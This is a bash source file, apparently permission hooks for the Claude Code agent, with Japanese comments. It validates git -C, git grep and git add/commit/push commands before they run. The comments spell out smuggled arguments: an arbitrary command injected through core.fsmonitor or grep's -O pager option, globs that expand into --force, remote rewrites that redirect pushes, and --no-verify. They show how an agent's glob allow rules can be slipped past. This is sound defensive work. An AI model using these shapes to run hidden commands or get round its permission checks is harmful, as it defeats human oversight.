#   `git -C /tmp -c core.fsmonitor='任意コマンド' status` にも一致する。
#   core.fsmonitor は status / diff / fetch / ls-files が index を更新する際に、
#   diff.external は diff の実行時に、いずれも無条件で起動される (実測)。
#   パスを実値に固定しない限り glob ではこの差し込みを排除できず、
#   Claude Code 自身も起動時に該当ルールを警告する。そこで allow から外し、
#   「サブコマンドより前に `-C <path>` 以外のトークンが無い」ことを
#   トークン単位で確認した上で hook が allow を返す。
#
# why サブコマンドより後ろのオプションは見ないか:
#   `--upload-pack` / `--output` / `--ext-diff` は確かに危険だが、-C の有無に
#   関係なく共有の has_dangerous_shape (lib/bash-safety.sh) が同じ基準で ask に倒す。
#   ここだけ別基準で絞ると、同じ操作が -C の有無で通ったり通らなかったりする
#   二重基準になるので、ここでは見ない。
is_safe_git_c() {
  local seg="$1"

  # why トークン化前に改行を弾く: tokenize_quoted は改行を含むトークンでも
  # 出力を改行区切りにするため、クォート内改行があるとトークン境界がずれて
  # サブコマンド位置を誤読する (is_safe_sed と同じ罠)。
  case "$seg" in
    *$'\n'*) return 1 ;;
  esac

  local t first=1 saw_c=0 saw_path=0 sub='' subarg='' nrest=0

  while IFS= read -r t; do
    if [ "$first" = 1 ]; then
      first=0
      # `/usr/bin/git` / `command git` / `sudo git` は対象外 (素の git だけを見る)。
      [ "$t" = 'git' ] || return 1
      continue
    fi
    if [ "$saw_c" = 0 ]; then
      # -C 以外が先に来る形 (`git -c ...` / `git --exec-path=... -C ...`) は、
      # 安全かを個別に判断できないので受理しない。`-C/path` の連結形もここで落ちる。
      [ "$t" = '-C' ] || return 1
      saw_c=1
      continue
    fi
    if [ "$saw_path" = 0 ]; then
      # `git -C -c core.pager=x status` のようにパス位置へオプションが来る形を弾く。
      case "$t" in -*) return 1 ;; esac
      saw_path=1
      continue
    fi
    if [ -z "$sub" ]; then
      sub="$t"
      continue
    fi
    nrest=$((nrest+1))
    if [ -z "$subarg" ]; then
      subarg="$t"
    fi
  done < <(tokenize_quoted "$seg")

  [ "$saw_path" = 1 ] || return 1

  # 許すサブコマンドは、静的 allow から外した `Bash(git -C * <sub>)` と同じ集合に限る
  # (hook 化で許可範囲を広げない)。
  # why 「読み取り専用」ではない: fetch は ref/object を、branch -D は ref を、
  # worktree add|remove はリポジトリの構成そのものを書き換える。
  # それでも通すのは、-C なし版 (`Bash(git fetch *)` 等) が静的 allow に載っており、
  # -C の有無で同じ操作の可否が変わる二重基準を作らないため。追加するときの基準は
  # 「読み取り専用か」ではなく「-C なし版が静的 allow にあるか」。
  case "$sub" in
    status|log|diff|show|branch|fetch|blame|rev-parse|ls-files|check-ignore|worktree)
      return 0
      ;;
    # remote は静的 allow と同じく、一覧 (引数なし)・`-v` だけ・get-url・show に限る。
    # add / set-url などで送り先の登録を書き換えると、後の push が書き換えた先へ確認なしで送られる
    # (_is_git_dest_change)。`git remote -v add` も add として動くので、`-v` は後ろに何も無いときだけ。
    remote)
      case "$subarg" in
        ''|get-url|show) return 0 ;;
        -v) [ "$nrest" = 1 ] && return 0 ;;
      esac
      return 1
      ;;
    # 引数なしの `git stash` は変更の退避 (書き込み) なので list に限定する。
    stash)
      [ "$subarg" = 'list' ] && return 0
      return 1
      ;;
  esac
  return 1
}

# `git grep ...` を構造判定する。
# 0: safe / 1: not safe
#
# why 静的 allow ではなく hook で見るか:
#   `Bash(git grep *)` は glob 照合なので `*` が空白をまたぎ、
#   `git grep -O'sh -c "任意コマンド"' pattern` にも一致する。-O
#   (--open-files-in-pager) は「マッチしたファイルを pager で開く」オプションだが、
#   pager として渡した文字列をシェル経由で起動するので、引数だけで任意コマンドが
#   走る (`git grep -O'echo X' pat` で echo の実行を実測)。is_safe_git_c と同じく
#   glob では排除できないため hook 側の構造判定に倒す。
#
# why ブラックリストではなくホワイトリスト:
#   is_safe_sed と同じ理由。「-O だけ落とす」形にすると、git が将来別の実行経路を
#   持つオプションを増やしたときに黙って穴が開く。受理するフラグを列挙し、
#   知らないフラグは一律 unsafe に倒せば、増えた側は自動的に落ちる。
#
# why 値を取るフラグを受理しないか:
#   `-e <pattern>` / `-f <file>` / `-C <n>` / `--max-depth <n>` は「次のトークンは
#   何か」の解釈が要る。arity を取り違えると値の位置に置いたフラグが bare トークン
#   扱いになって検査をすり抜ける (is_safe_gh_rest が抱えている誤差と同種)。
#   解釈そのものを不要にするため値を取らないフラグだけを受理する。実ログ上の
#   使用実績も -n / -l / pathspec の `--` / rev 指定に収まっており実害が無い。
#
# why textconv 系を入れないか:
#   --textconv はリポジトリの .gitattributes に書かれたフィルタを起動する。
#   `git diff` が diff.external で同じ経路を持つのと同種だが、あちらは -C なし版が
#   静的 allow に載っている既存の受け入れ。ここは新規に開ける口なので広げない。
is_safe_git_grep() {
  local seg="$1"

  # why トークン化前に改行を弾く: is_safe_sed / is_safe_git_c と同じ罠。
  # tokenize_quoted の出力が改行区切りなのでトークン境界がずれ、
  # クォート内改行を挟んだ `-O` がフラグ位置から外れて見える。
  case "$seg" in
    *$'\n'*) return 1 ;;
  esac

  local t first=1 saw_grep=0 rest ch
  while IFS= read -r t; do
    if [ "$first" = 1 ]; then
      first=0
      # `/usr/bin/git` / `command git` / `sudo git` は対象外 (素の git だけを見る)。
      [ "$t" = 'git' ] || return 1
      continue
    fi
    if [ "$saw_grep" = 0 ]; then
      # `git -c core.pager=x grep` のようにサブコマンド前へ差し込む形を弾く。
      [ "$t" = 'grep' ] || return 1
      saw_grep=1
      continue
    fi
    case "$t" in
      # 値を取らない long form だけを列挙する。
      --cached|--no-cached|--index|--no-index|--untracked|--no-untracked|\
      --exclude-standard|--no-exclude-standard|--recurse-submodules|\
      --no-recurse-submodules|--invert-match|--ignore-case|--word-regexp|--text|\
      --extended-regexp|--basic-regexp|--fixed-strings|--perl-regexp|\
      --line-number|--column|--full-name|--files-with-matches|--name-only|\
      --files-without-match|--null|--only-matching|--count|--break|--heading|\
      --show-function|--function-context|--quiet|--all-match|--recursive)
        ;;
      # 色指定は値を取りうるが `=` 連結形なので次トークンを食わない。
      --color|--no-color|--color=*)
        ;;
      # pathspec 区切り。
      --)
        ;;
      # `-3` は -C 3 の shortcut。数字だけなら次トークンを食わない。
      -[0-9]*)
        case "$t" in *[!0-9-]*) return 1 ;; esac
        ;;
      # 連結短縮形 (`-ni` 等)。全文字が値を取らないフラグのときだけ受理する。
      # why 1 文字ずつ見るか: `-nO` のように安全な文字へ紛れ込ませる形を落とすため。
      -*)
        rest="${t#-}"
        [ -n "$rest" ] || return 1
        while [ -n "$rest" ]; do
          ch="${rest%"${rest#?}"}"
          rest="${rest#?}"
          case "$ch" in
            n|i|w|a|I|E|G|F|P|H|h|l|L|z|o|c|v|q|p|W|r) ;;
            *) return 1 ;;
          esac
        done
        ;;
      # bare トークン (パターン / rev / pathspec) は読み取り対象を指すだけなので自由。
      *)
        ;;
    esac
  done < <(tokenize_quoted "$seg")

  [ "$saw_grep" = 1 ]
}

# ---- git の add / commit / push -------------------------------------------------
# add / commit はどのリポでも、push は許可の一覧に載ったリポへのものだけを通す。どれも引数の規則
# (_gw_args_ok) は掛ける。静的 ask (`Bash(git push *)` 等) は置かない — 静的 ask は PreToolUse の allow より強く、
# PermissionRequest の allow は cmux の feed hook が同居すると確認ダイアログに負ける (gh api と同じ理由。
# hook-permission.md)。通せないものは pretool_decision が ask に倒す。
#
# 許可の一覧: 1 行に「リポの識別子 (host/owner/name)」と「通す操作 (push)」。
# 識別子は、push の行き先になるリモートの push URL を _gw_identity で直したもの。
GIT_WRITE_ALLOW_FILE="${GIT_WRITE_ALLOW_FILE:-$HOME/.claude/hooks/git-write-allow.list}"
# 公開リポ (dotfiles) に名前を出せない非公開リポを載せる、2 つ目の許可の一覧。書式は GIT_WRITE_ALLOW_FILE と同じで、無ければ読まない。
GIT_WRITE_ALLOW_PRIVATE_FILE="${GIT_WRITE_ALLOW_PRIVATE_FILE:-$HOME/.claude/hooks/git-write-allow.private.list}"
# hook 入力の cwd (main が入れる)。空なら -C の無い git push は通さない。
GW_CWD="${GW_CWD:-}"
# evaluate_command が、後ろの書き込みの行き先を変えうるセグメント (_gw_changes_env) を見たら立てる。push だけが見る。
# why: `cd` や `git branch` は静的 allow (safe-prefix) にあるので、`cd /別のリポ && git push` や
# `git branch -u x/main && git push` は全セグメントが safe になりうる。hook が調べられるのは
# 実行前の cwd と設定なので、その後の書き込みの行き先を確定できない。
GW_ENV_CHANGED=0
# evaluate_command が、環境 (変数・関数・alias) を変えうるセグメント (_gw_changes_vars) を見たら立てる。
# add / commit も見る。git は環境変数で設定を差し込める (GIT_CONFIG_PARAMETERS で core.fsmonitor・
# core.hooksPath 等) ので、行き先を問わない add / commit でも、前で環境を変えた形は確認に回す。
GW_VARS_CHANGED=0

# git の add / commit / push が語の並びとして現れるか (_normalize_for_mention を通した文字列で見る)。
# 1 つ目の枝: `git` の後にオプション (と値) が並んでから add / commit / push が来る形。
#   `git log --grep push` は log が先に来るので当たらない。
# 2 つ目の枝: `git -C` の後、同じ行・同じセグメントのどこかに add / commit / push が語として来る形。
#   正規化でクォートが消えるので、`git -C "/a b" push` はパスが 2 語に割れて 1 つ目の枝に当たらない。
# git を [Gg?*][Ii?*][Tt?*] で拾うのは gh と同じ理由 (APFS は大小文字を区別しない・glob で書ける)。
# `jj git push` も `git push` を含むので当たる。
_GW_WORD_RE='[Gg?*][Ii?*][Tt?*]'
# 同じコマンドの中の語の並び (; & | と改行を越えない)。タブは bash では語の区切りなので含める。
# [:cntrl:] で改行を除く書き方ではタブも除かれる
_GW_GAP_RE="[^;&|"$'\n'"]"
# `git` から、サブコマンドの直前までの部分 (上の 2 つの枝)。下の _GIT_DEST_* も同じものを使う
_GW_BEFORE_SUB_RE="(^|[^A-Za-z0-9_.-])${_GW_WORD_RE}(([[:space:]]+-[^[:space:]]*([[:space:]]+[^-[:space:]][^[:space:]]*)?)*[[:space:]]+|[[:space:]]+-C[[:space:]]${_GW_GAP_RE}*[[:space:]])"
_GIT_WRITE_MENTION_RE="${_GW_BEFORE_SUB_RE}(add|commit|push)([^A-Za-z0-9_-]|\$)"
# サブコマンドの位置の語に * ? [ がある形 (`git p?sh`・`git -C a* log`) は、展開後に add / commit / push に
# なりうるので、書き込みの語が現れたものとして扱う。
# _GW_BEFORE_SUB_RE と違い、次の語を値として飛ばすのは値を取るオプション (-C・-c など) の後ろだけにする。
# どのオプションの後ろも飛ばすと、`git --no-pager diff -- *.ts` の *.ts をサブコマンドの位置と読む。
# 語を ASCII の英数字と _ . - * ? [ ] に限るのは、heredoc の本文の「git は?」を拾わないため。
# 日本語を含む語は展開しても push などにならない
_GIT_GLOB_SUB_RE="(^|[^A-Za-z0-9_.-])${_GW_WORD_RE}([[:space:]]+(-[Cc]|--git-dir|--work-tree|--namespace|--config-env|--super-prefix)[[:space:]]+[^[:space:]]+|[[:space:]]+-[^[:space:]]*)*[[:space:]]+[]A-Za-z0-9_.*?[-]*[][*?][]A-Za-z0-9_.*?[-]*([[:space:];&|]|\$)"

# 純粋判定: 文字列に git の add / commit / push が語として現れるか。
_mentions_git_write() {
  [[ "$(_normalize_for_mention "$1")" =~ $_GIT_WRITE_MENTION_RE ]]
}

# 送り先の登録 (リモートとその URL) を書き換える git の操作。
# why 確認に回す: push は登録済みのリモートの URL で判定するので、先に登録を書き換えられると、
#   後の push が書き換えた先へ確認なしで送られる (`git remote add x <一覧のリポ>` の後、別の呼び出しで
#   `git push x`)。1 つのコマンドの中なら GW_ENV_CHANGED で止まるが、呼び出しをまたぐと見えない。
#   登録済みのリモートだけを信じる代わりに、登録の書き換えそのものを確認させる。
# - git remote の add / set-url / rename / remove / rm。`git remote -v add` も add として動く (実測) ので、
#   remote とサブコマンドの間のオプションを読み飛ばす
# - git config のうち、行き先を決めるキー (remote.* / url.* の insteadOf・pushInsteadOf / branch.* の
#   remote・pushRemote / include.*・includeIf.* で読み込む別ファイル) か、セクション丸ごとの変更・エディタ。
#   キーの大小文字は git が区別しないので両方拾う。読み取り (`git config --get remote.origin.url`) も
#   確認に倒れる (行き先は `git remote -v` / `get-url` で確認なしに読める)
_GIT_DEST_REMOTE_RE="${_GW_BEFORE_SUB_RE}remote([[:space:]]+-[^[:space:]]*)*[[:space:]]+(add|set-url|rename|remove|rm)([^A-Za-z0-9_-]|\$)"
_GIT_DEST_CONFIG_KEY_RE='([Rr][Ee][Mm][Oo][Tt][Ee]|[Uu][Rr][Ll]|[Bb][Rr][Aa][Nn][Cc][Hh]|[Ii][Nn][Cc][Ll][Uu][Dd][Ee]([Ii][Ff])?)\.'
_GIT_DEST_CONFIG_ACT_RE='(-e|--edit|edit|--rename-section|--remove-section|rename-section|remove-section)([[:space:]]|$)'
# config の直後は空白に限る。限らないと `git -C <パス> diff config/branch.yml` のパスを config サブコマンドと読む
_GIT_DEST_CONFIG_RE="${_GW_BEFORE_SUB_RE}config([[:space:]](${_GW_GAP_RE}*[^A-Za-z0-9_.-])?${_GIT_DEST_CONFIG_KEY_RE}|([[:space:]]${_GW_GAP_RE}*)?[[:space:]]${_GIT_DEST_CONFIG_ACT_RE})"

# 純粋判定: 文字列 $1 に、送り先の登録を書き換える git の操作が語として現れるか。正規化はしない
# (pretool_decision は正規化済みの文字列を、is_safe_segment は生のセグメントを渡す)。
_is_git_dest_change() {
  [[ "$1" =~ $_GIT_DEST_REMOTE_RE || "$1" =~ $_GIT_DEST_CONFIG_RE ]]
}

# 純粋判定: セグメントが、後ろの git の書き込みの行き先を変えうるか (GW_ENV_CHANGED を立てる対象)。
# - 作業ディレクトリか環境を変えるもの (cd・export・変数の代入など)
# - 読み取りと add / commit / push 以外の git コマンド。行き先は実行前の設定で調べるので、
#   `git branch -u x/main` / `git checkout <別のブランチ>` の後の push を、調べた行き先と違う所へ送りうる。
#   `git -C <パス> branch ...` も同じ (is_safe_git_c が branch を通す)。サブコマンドを読めない
#   git のセグメント (`git -c ...` など) も変えうる側に数える。登録そのものの書き換え (`git remote add` 等) は
#   _is_git_dest_change がセグメント単体で落とす
# push を含めるのは、`git push -u <リモート>` が変える追跡先は、そのセグメント自身が一覧で確かめた行き先だから。
# 環境を変えるもの (_GW_VARS_CHANGE_RE) は _gw_changes_vars も見る。cd 等と git コマンドはこちらだけ
_GW_VARS_CHANGE_RE='^(export|unset|source|\.|set|declare|typeset|readonly|local|alias|eval|exec|builtin)([[:space:]]|$)|^[A-Za-z_][A-Za-z0-9_]*(\[[^]]*\])?\+?='
_GW_ENV_CHANGE_RE="^(cd|pushd|popd)([[:space:]]|\$)|${_GW_VARS_CHANGE_RE}"
_GW_GIT_SUB_RE='^git([[:space:]]+-C[[:space:]]+[^[:space:]]+)?[[:space:]]+([A-Za-z][A-Za-z-]*)([[:space:]]|$)'
_gw_changes_env() {
  local seg="$1"
  [[ "$seg" =~ $_GW_ENV_CHANGE_RE ]] && return 0
  case "$seg" in git|git[[:space:]]*) ;; *) return 1 ;; esac
  if [[ "$seg" =~ $_GW_GIT_SUB_RE ]]; then
    case "${BASH_REMATCH[2]}" in
      status|log|diff|show|rev-parse|ls-files|blame|check-ignore|grep|add|commit|push) return 1 ;;
    esac
  fi
  return 0
}

# 純粋判定: セグメントが、後ろの git の書き込みが動く環境 (変数・関数・alias) を変えうるか
# (GW_VARS_CHANGED を立てる対象。add / commit も見る)。export・変数の代入・source・eval など。
# cd / pushd / popd と git コマンドは行き先を変えるだけなので含めない (_gw_changes_env が push に対して見る)
_gw_changes_vars() {
  [[ "$1" =~ $_GW_VARS_CHANGE_RE ]]
}

# 純粋変換: リモートの URL をリポの識別子 (host/owner/name、小文字) にする。直せなければ何も出さない。
# scp 形式 (git@host:owner/name.git)・ssh:// / https:// (userinfo・ポート付きを含む) を受ける。
# ローカルパスと file:// は識別子にしない (一覧に載せようがないので通さない)。
_GW_URL_CHARS='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789._~:/@-'
_gw_identity() {
  local u="$1" host path
  # why 使える文字を 1 字ずつ数え上げ、それ以外を含む URL は識別子にしない。https の ?・ssh:// と git:// の
  #   %xx・[ ] で囲んだホストは、下の切り出しと git の読み方がずれ、一覧のリポに見えても git は別のホストへ
  #   繋ぐ。どれも実測で、例は self-test の assert_identity にある。除く文字を並べる書き方では漏れが残り、
  #   範囲 (a-z) は当たる文字が locale で広がる。
  #   @ は 1 つまでにして userinfo とホストの境を 1 通りにする。`::` は補助プログラムに渡す形 (<方式>::<アドレス>)
  #   で、行き先を補助プログラムが決める。
  case "$u" in *[!"$_GW_URL_CHARS"]*|*@*@*|*::*) return 0 ;; esac
  case "$u" in
    # ssh / git / http / https 以外の方式は識別子にしない。git は知らない方式を git-remote-<方式> という
    # 補助プログラムに渡し、行き先はその補助プログラムが決める。file:// もここで落ちる
    ssh://*|git://*|http://*|https://*) ;;
    *://*) return 0 ;;
  esac
  case "$u" in
    *://*)
      u="${u#*://}"
      host="${u%%/*}"
      [ "$host" != "$u" ] || return 0
      path="${u#*/}"
      host="${host##*@}"
      host="${host%%:*}"
      ;;
    *:*)
      host="${u%%:*}"
      path="${u#*:}"
      case "$host" in */*) return 0 ;; esac
      host="${host##*@}"
      ;;
    *) return 0 ;;
  esac
  path="${path#/}"; path="${path%/}"; path="${path%.git}"
  [ -n "$host" ] && [ -n "$path" ] || return 0
  case "$path" in *..*|*[[:space:]]*) return 0 ;; esac
  printf '%s/%s' "$host" "$path" | LC_ALL=C tr '[:upper:]' '[:lower:]'
}

# 許可の一覧 (公開の分と非公開の分) を GW_ALLOW_LIST に読む (小文字にそろえる)。
# self-test が先に入れていればそれを使う。
_gw_load_allow_list() {
  [ -z "${GW_ALLOW_LIST+x}" ] || return 0
  GW_ALLOW_LIST=''
  local f text
  for f in "$GIT_WRITE_ALLOW_FILE" "$GIT_WRITE_ALLOW_PRIVATE_FILE"; do
    [ -r "$f" ] || continue
    text="$(LC_ALL=C tr '[:upper:]' '[:lower:]' < "$f")" || continue
    # why 改行を足す: $(...) は末尾の改行を落とすので、足さないと 2 つ目のファイルの先頭の行が
    # 1 つ目の最後の行の操作の続きとして読まれる
    GW_ALLOW_LIST+="${text}"$'\n'
  done
}

# 純粋判定: 識別子 $1 のリポに操作 $2 を通してよいか。$3 は許可の一覧の中身 (小文字)。
_gw_permitted() {
  local id="$1" op="$2" list="$3" line rid ops
  [ -n "$id" ] || return 1
  while IFS= read -r line; do
    line="${line%%#*}"
    rid=''; ops=''
    read -r rid ops <<< "$line" || true
    # read は、ops に入る行の残りの部分のタブをそのまま残す。下の case は空白区切りで照合するので、空白に直す
    ops="${ops//$'\t'/ }"
    [ "$rid" = "$id" ] || continue
    case " $ops " in *" $op "*) return 0 ;; esac
  done <<< "$list"
  return 1
}

# 純粋判定: セグメントが `git [-C <パス>] <add|commit|push> ...` の形か。
# 形なら GW_OP / GW_DIR_ARG / GW_ARGS を埋めて 0、形が違えば 1。
# `git -c ... push` / `GIT_DIR=x git push` / `command git push` は形が違う扱いにする
# (呼び出し側で「書き込みの語が決まった形以外で現れる」として通さない)。
#
# why 改行は commit だけ認める: 複数行のコミットメッセージ (`-m '1 行目<改行><改行>本文'`) を通すため。
#   tokenize_quoted は改行を含むトークンを複数行に分けて出すので、分かれた断片がサブコマンドの
#   位置に来ると読み違える (is_safe_git_c と同じ罠)。そこで改行があるときは、`commit` までの
#   先頭部分がクォートを含まない素の語の並びであることを生の文字列で確かめる。断片が現れるのは
#   commit の後ろだけになり、_gw_args_ok は断片をオプションと見誤っても確認に倒れる側にしか動かない。
_GW_MULTILINE_HEAD_RE="^git([[:space:]]+-C[[:space:]]+[^[:space:]'\"\\\`]+)?[[:space:]]+commit([[:space:]]|\$)"
#
# GW_SUB には、`git [-C <パス>] <サブコマンド>` の形が素直に読めたときのサブコマンドを入れる (書き込みでなくても)。
# `git -C <パス> worktree add ...` の add は worktree の引数で、git add ではない。呼び出し側は GW_SUB が
# 書き込み以外なら「書き込みの語が決まった形以外で現れる」として落とさず、is_safe_git_c 等の判定に任せる。
_gw_parse() {
  local seg="$1" t i=1
  local -a toks=()
  GW_OP=''; GW_DIR_ARG=''; GW_ARGS=(); GW_SUB=''
  case "$seg" in
    *$'\n'*) [[ "$seg" =~ $_GW_MULTILINE_HEAD_RE ]] || return 1 ;;
  esac
  while IFS= read -r t; do
    # has_unsafe_metachar が読み飛ばす出力の破棄・fd の複製は引数ではないので外す
    # (残すと `git push 2>&1` の 2>&1 が行き先に見える)
    case "$t" in '2>/dev/null'|'1>/dev/null'|'&>/dev/null'|'>/dev/null'|'2>&1') continue ;; esac
    toks+=("$t")
  done < <(tokenize_quoted "$seg")
  [ "${#toks[@]}" -ge 2 ] && [ "${toks[0]}" = 'git' ] || return 1
  if [ "${toks[1]}" = '-C' ]; then
    [ "${#toks[@]}" -ge 4 ] || return 1
    GW_DIR_ARG="${toks[2]}"
    i=3
  fi
  case "${toks[$i]}" in
    [A-Za-z]*) GW_SUB="${toks[$i]}" ;;
  esac
  case "${toks[$i]}" in
    add|commit|push) GW_OP="${toks[$i]}" ;;
    *) return 1 ;;
  esac
  GW_ARGS=("${toks[@]:$((i+1))}")
  return 0
}

# 純粋判定: セグメント $1 に、トークン化 (tokenize_quoted) と bash の読み方がずれる形があるか。
# 0: ずれる形がある (理由は _why) / 1: 無い。$2 は glob の見方、$3 が 1 なら空の引数も見る。
#   $2 = 0: glob を見ない / 1: クォート外の * ? [ をすべて落とす /
#        2: 語の先頭にある * ? [ と、- で始まる語の中の * ? [ だけ落とす
# - 空の引数 ('' や "" だけの語): tokenize_quoted は捨てるが、bash は空の引数として渡す。`git -C '' add log -f`
#   はトークンでは「-C add の log」と読めるが、git は -C '' を今のディレクトリとして add -f を実行する
# - クォート外の * ? [: bash がファイル名に展開する。`git push origin ?-force` は --force という名前の
#   ファイルがあれば --force に、`[+]main` は +main になり、フラグと refspec の検査を素通りする。
#   展開で語が増えると後ろの引数がずれる (`git -C a* log -f` は a と add というファイルがあれば add -f になる)。
#   2 は、語が増えても引数の意味が変わらないコマンドにだけ使う。先頭が普通の文字の語は展開しても
#   同じ先頭の語にしかならず、フラグに化けない
_seg_misreadable() {
  local s="$1" glob="$2" empty="$3"
  # why 宣言を分ける: 同じ local の中の ${#s} は s の代入より先に展開され、set -u で hook ごと落ちる
  # first: 今の語の、クォートを外した後の先頭の文字
  local i=0 len=${#s} ch in_single=0 in_double=0 quoted=0 chars=0 first=''
  while [ "$i" -lt "$len" ]; do
    ch="${s:$i:1}"
    if [ "$in_single" = 1 ]; then
      if [ "$ch" = "'" ]; then in_single=0; else chars=1; first="${first:-$ch}"; fi
    elif [ "$in_double" = 1 ]; then
      case "$ch" in
        '\') chars=1; first="${first:-$ch}"; i=$((i+1)) ;;
        '"') in_double=0 ;;
        *) chars=1; first="${first:-$ch}" ;;
      esac
    else
      case "$ch" in
        "'") in_single=1; quoted=1 ;;
        '"') in_double=1; quoted=1 ;;
        '\') chars=1; first="${first:-${s:$((i+1)):1}}"; i=$((i+1)) ;;
        [[:space:]])
          if [ "$empty" = 1 ] && [ "$quoted" = 1 ] && [ "$chars" = 0 ]; then
            _why '空の引数 ('"''"' や "" だけの語) があり、引数の並びを読み違える'
            return 0
          fi
          quoted=0; chars=0; first=''
          ;;
        '*'|'?'|'[')
          if [ "$glob" = 1 ]; then
            _why 'クォートの外に * ? [ があり、bash がファイル名に展開した後の引数 (フラグ・refspec) を判定できない'
            return 0
          fi
          if [ "$glob" = 2 ] && { [ -z "$first" ] || [ "$first" = '-' ]; }; then
            _why 'クォートの外の * ? [ が語の先頭か - で始まる語の中にあり、bash がファイル名に展開するとフラグに化けうる'
            return 0
          fi
          chars=1; first="${first:-$ch}"
          ;;
        *) chars=1; first="${first:-$ch}" ;;
      esac
    fi
    i=$((i+1))
  done
  if [ "$empty" = 1 ] && [ "$quoted" = 1 ] && [ "$chars" = 0 ]; then
    _why '空の引数 ('"''"' や "" だけの語) があり、引数の並びを読み違える'
    return 0
  fi
  return 1
}

# 純粋判定: 短縮オプションの連なり $1 (先頭の - を除いた文字列) に、値を取る文字 ($3 の各文字) より前に
# 文字 $2 のどれかが現れるか。`-nm x` は n を含むが、`-mn` の n は -m の値。
_gw_short_has() {
  local rest="$1" bad="$2" stop="$3" ch
  while [ -n "$rest" ]; do
    ch="${rest%"${rest#?}"}"
    rest="${rest#?}"
    case "$ch" in [A-Za-z]) ;; *) return 1 ;; esac
    case "$bad" in *"$ch"*) return 0 ;; esac
    case "$stop" in *"$ch"*) return 1 ;; esac
  done
  return 1
}

# 純粋判定: 短縮オプションの連なり $1 (先頭の - を除いた文字列) の全文字が $2 に含まれるか。
_gw_short_only() {
  local rest="$1" ok="$2" ch
  [ -n "$rest" ] || return 1
  while [ -n "$rest" ]; do
    ch="${rest%"${rest#?}"}"
    rest="${rest#?}"
    case "$ok" in *"$ch"*) ;; *) return 1 ;; esac
  done
  return 0
}

# 純粋判定: 操作 $1 の引数 ($2 以降) が確認なしで通せる形か。push なら GW_PUSH_REPO に行き先
# (最初の位置引数。省略なら空) を入れる。通せなければ理由を _why に残して 1。
#
# add / push は受理するフラグを列挙する (知らないフラグは確認へ)。git は一意に決まる省略形を
# 受け付けるので (`--forc` が --force になる)、危険なフラグを列挙して落とす方式は漏れる。
# commit だけは落とすフラグを列挙する: 位置引数がパスだけの add / push と違い、commit は
# メッセージの断片 (改行で割れたもの) がトークンに混じるので、列挙して受理する方式だと箇条書きの
# `- 項目` まで未知のフラグになる。commit で困るのは hook を飛ばす --no-verify / -n だけで、
# 行き先を変えるものも、強制するものも無い。
_gw_args_ok() {
  local op="$1" t after_dd=0
  shift
  local -a pos=()
  GW_PUSH_REPO=''
  case "$op" in
    add)
      for t in "$@"; do
        [ "$after_dd" = 0 ] || continue
        case "$t" in
          --) after_dd=1 ;;
          -A|--all|-u|--update|-N|--intent-to-add|-v|--verbose|-n|--dry-run|--no-all|--ignore-removal) ;;
          # why ${t}: bash 3.2 は `$t。` の全角文字のバイトまで変数名に読み、unbound variable で hook ごと落ちる
          --*) _why "git add の確認なしで通すフラグに無い (${t}。-f は .gitignore 済みのファイルも加える)"; return 1 ;;
          -?*)
            _gw_short_only "${t#-}" 'AuNvn' || { _why "git add の確認なしで通すフラグに無い ($t)"; return 1; }
            ;;
        esac
      done
      ;;
    commit)
      for t in "$@"; do
        case "$t" in
          --no-veri*) _why 'git commit --no-verify はコミット前の hook を飛ばす'; return 1 ;;
          -[A-Za-z]*)
            if _gw_short_has "${t#-}" 'n' 'mFcCtSu'; then
              _why "git commit -n (--no-verify) はコミット前の hook を飛ばす ($t)"; return 1
            fi
            ;;
        esac
      done
      ;;
    push)
      for t in "$@"; do
        case "$t" in
          -u|--set-upstream|--tags|--follow-tags|-v|--verbose|-q|--quiet|--progress|--no-progress|-n|--dry-run|--porcelain|--atomic) ;;
          --*) _why "git push の確認なしで通すフラグに無い (${t}。強制・削除・行き先の変更を含む)"; return 1 ;;
          -) _why 'git push の引数に - だけのトークンがある'; return 1 ;;
          -?*)
            _gw_short_only "${t#-}" 'uvqn' || { _why "git push の確認なしで通すフラグに無い ($t)"; return 1; }
            ;;
          *) pos+=("$t") ;;
        esac
      done
      if [ "${#pos[@]}" -gt 0 ]; then
        GW_PUSH_REPO="${pos[0]}"
        for t in "${pos[@]:1}"; do
          case "$t" in
            +*) _why "git push の強制 (+ 付きの refspec: $t)"; return 1 ;;
            :*) _why "git push のリモートのブランチの削除 (: で始まる refspec: $t)"; return 1 ;;
          esac
        done
      fi
      ;;
    *) return 1 ;;
  esac
  return 0
}

# 照会 (git の設定を読む): ディレクトリ $1 のリポで push ($2) の行き先になる push URL を 1 行ずつ出す。
# $3 は push の位置引数の行き先 (省略なら空)。登録済みのリモート名でなければ (URL・パス・未登録の名前) 3、
# ほかの理由で決まらなければ 1。
# why URL を受けない: 行き先の URL だけでは、送る中身がどのリポのものかを確かめられない。会社のリポの中で
#   `git push <一覧のリポの URL> HEAD` とすると、会社のコミットが一覧のリポへ確認なしで送られる。
#   登録済みのリモートに限れば、行き先はそのリポの設定に従い、登録の書き換えは _is_git_dest_change が確認させる。
# 省略時のリモートは git push と同じ順 (branch.<名前>.pushRemote → remote.pushDefault →
# branch.<名前>.remote → origin) で決める。URL は remote get-url --push で取るので、
# pushurl と insteadOf / pushInsteadOf を反映した実際の行き先になる。
# 読むのは設定だけで、index には触れない (core.fsmonitor 等は起動しない)。
_gw_resolve_urls() {
  local dir="$1" op="$2" repo="$3" branch='' remote=''
  git -C "$dir" rev-parse --git-dir >/dev/null 2>&1 || return 1
  if [ "$op" = 'push' ] && [ -n "$repo" ]; then
    git -C "$dir" config --get "remote.${repo}.url" >/dev/null 2>&1 || return 3
    remote="$repo"
  else
    branch="$(git -C "$dir" symbolic-ref --short -q HEAD 2>/dev/null)" || branch=''
    if [ -n "$branch" ]; then
      remote="$(git -C "$dir" config --get "branch.${branch}.pushRemote" 2>/dev/null)" || remote=''
    fi
    [ -n "$remote" ] || remote="$(git -C "$dir" config --get remote.pushDefault 2>/dev/null)" || remote=''
    if [ -z "$remote" ] && [ -n "$branch" ]; then
      remote="$(git -C "$dir" config --get "branch.${branch}.remote" 2>/dev/null)" || remote=''
    fi
    [ -n "$remote" ] || remote='origin'
  fi
  git -C "$dir" remote get-url --push --all "$remote" 2>/dev/null
}

# 判定 (リポの設定を読む): コマンド中の git の add / commit / push がすべて、分けた後に確認なしで通りうる形と
# 読めるなら 0。長い複合コマンドを差し戻して分けさせてよいかに使う (lib/bash-safety.sh の split_gate_wants_split)。
# 分けた後は 1 つずつ is_allowed_git_write が判定するので、ここでは分けた後に確認なしで通りうるかだけを見る。
